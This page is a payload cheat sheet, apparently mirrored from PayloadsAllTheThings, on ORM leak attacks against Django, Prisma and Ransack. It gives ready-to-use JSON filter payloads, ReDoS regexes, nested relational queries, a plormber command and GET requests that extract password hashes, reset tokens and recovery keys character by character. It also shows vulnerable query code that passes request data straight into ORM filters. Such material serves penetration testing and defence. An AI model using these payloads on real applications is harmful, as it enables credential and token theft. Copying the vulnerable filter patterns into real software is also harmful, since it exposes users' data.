# ORM Leak

Source page: https://hexbrainai.com/payloads/ORM%20Leak

## Overview

> An ORM leak vulnerability occurs when sensitive information, such as database structure or user data, is unintentionally exposed due to improper handling of ORM queries. This can happen if the application returns raw error messages, debug information, or allows attackers to manipulate queries in ways that reveal underlying data.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#orm-leak

## Django (Python)

The following code is a basic example of an ORM querying the database.

python
2 lines
Copy

```
users = User.objects.filter(**request.data)
serializer = UserSerializer(users, many=True)
```

The problem lies in how the Django ORM uses keyword parameter syntax to build QuerySets. By utilizing the unpack operator (
**
), users can dynamically control the keyword arguments passed to the filter method, allowing them to filter results according to their needs.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#django-python

## Django (Python) > Query filter

The attacker can control the column to filter results by.
The ORM provides operators for matching parts of a value. These operators can utilize the SQL LIKE condition in generated queries, perform regex matching based on user-controlled patterns, or apply comparison operators such as < and >.

json
4 lines
Copy

```
{
  "username": "admin",
  "password__startswith": "p"
}
```

Interesting filter to use:

- __startswith
- __contains
- __regex

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#query-filter

## Django (Python) > Relational Filtering

Let's use this great example from
PLORMBING YOUR DJANGO ORM, by Alex Brown

[image
: UML-example-app-simplified-highlight
]

We can see 2 type of relationships:

- One-to-One relationships
- Many-to-Many Relationships

Sources:
- https://www.elttam.com/blog/plormbing-your-django-orm/
- https://cdn.prod.website-files.com/6971f0e051b588235e8acf7b/69c28ab386b7948b108ecc8b_69b98986947782073459457e_UML-example-app-simplified-highlight1.avif
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#relational-filtering

## Django (Python) > Relational Filtering > One-to-One

Filtering through user that created an article, and having a password containing the character
p
.

json
3 lines
Copy

```
{
  "created_by__user__password__contains": "p"
}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#one-to-one

## Django (Python) > Relational Filtering > Many-to-Many

Almost the same thing but you need to filter more.

- Get the user IDS: created_by__departments__employees__user__id
- For each ID, get the username: created_by__departments__employees__user__username
- Finally, leak their password hash: created_by__departments__employees__user__password

Use multiple filters in the same request:

json
4 lines
Copy

```
{
  "created_by__departments__employees__user__username__startswith": "p",
  "created_by__departments__employees__user__id": 1
}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#many-to-many

## Django (Python) > Error-based leaking - ReDOS

If Django use MySQL, you can also abuse a ReDOS to force an error when the filter does not properly match the condition.

json
5 lines
Copy

```
{"created_by__user__password__regex": "^(?=^pbkdf1).*.*.*.*.*.*.*.*!!!!$"}
// => Return something

{"created_by__user__password__regex": "^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}  
// => Error 500 (Timeout exceeded in regular expression match)
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#error-based-leaking---redos

## Prisma (Node.JS)

Tools
:

- elttam/plormber - tool for exploiting ORM Leak time-based vulnerabilities ps1 7 lines Copy 1 2 3 4 5 6 7 plormber prisma-contains \ --chars '0123456789abcdef' \ --base-query-json '{"query": {PAYLOAD}}' \ --leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \ --contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \ --verbose-stats \ https://some.vuln.app/articles/time-based;

Example
:

Example of an ORM leak in Node.JS with Prisma.

javascript
3 lines
Copy

```
const posts = await prisma.article.findMany({
  where: req.query.filter as any // Vulnerable to ORM Leaks
})
```

Use the include to return all the fields of user records that have created an article

json
7 lines
Copy

```
{
  "filter": {
    "include": {
      "createdBy": true
    }
  }
}
```

Select only one field

json
11 lines
Copy

```
{
  "filter": {
    "select": {
      "createdBy": {
        "select": {
          "password": true
        }
      }
    }
  }
}
```

Sources:
- https://github.com/elttam/plormber
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#prisma-nodejs

## Prisma (Node.JS) > Relational Filtering > One-to-One

- filter[createdBy][resetToken][startsWith]=06

Sources:
- http://127.0.0.1:9900/articles?filter%5BcreatedBy%5D%5BresetToken%5D%5BstartsWith%5D=
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#one-to-one

## Prisma (Node.JS) > Relational Filtering > Many-to-Many

json
33 lines
Copy

```
{
  "query": {
    "createdBy": {
      "departments": {
        "some": {
          "employees": {
            "some": {
              "departments": {
                "some": {
                  "employees": {
                    "some": {
                      "departments": {
                        "some": {
                          "employees": {
                            "some": {
                              "{fieldToLeak}": {
                                "startsWith": "{testStartsWith}"
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#many-to-many

## Ransack (Ruby)

Only in Ransack <
4.0.0
.

[image
: ransack_bruteforce_overview
]

- Extracting the reset_password_token field of a user ps1 6 lines Copy 1 2 3 4 5 6 GET /posts?q[user_reset_password_token_start]=0 -> Empty results page GET /posts?q[user_reset_password_token_start]=1 -> Empty results page GET /posts?q[user_reset_password_token_start]=2 -> Results in page GET /posts?q[user_reset_password_token_start]=2c -> Empty results page GET /posts?q[user_reset_password_token_start]=2f -> Results in page
- Target a specific user and extract his recoveries_key ps1 Copy GET /labs?q[creator_roles_name_cont]=​superadmin​​&q[creator_recoveries_key_start]=0

Sources:
- https://assets-global.website-files.com/5f6498c074436c349716e747/63ceda8f7b5b98d68365bdee_ransack_bruteforce_overview-p-1600.png
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#ransack-ruby

## CVE

- CVE-2023-47117: Label Studio ORM Leak
- CVE-2023-31133: Ghost CMS ORM Leak
- CVE-2023-30843: Payload CMS ORM Leak

Sources:
- https://github.com/HumanSignal/label-studio/security/advisories/GHSA-6hjj-gq77-j4qw
- https://github.com/TryGhost/Ghost/security/advisories/GHSA-r97q-ghch-82j9
- https://github.com/payloadcms/payload/security/advisories/GHSA-35jj-vqcf-f2jf
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/ORM%20Leak/README.md#cve
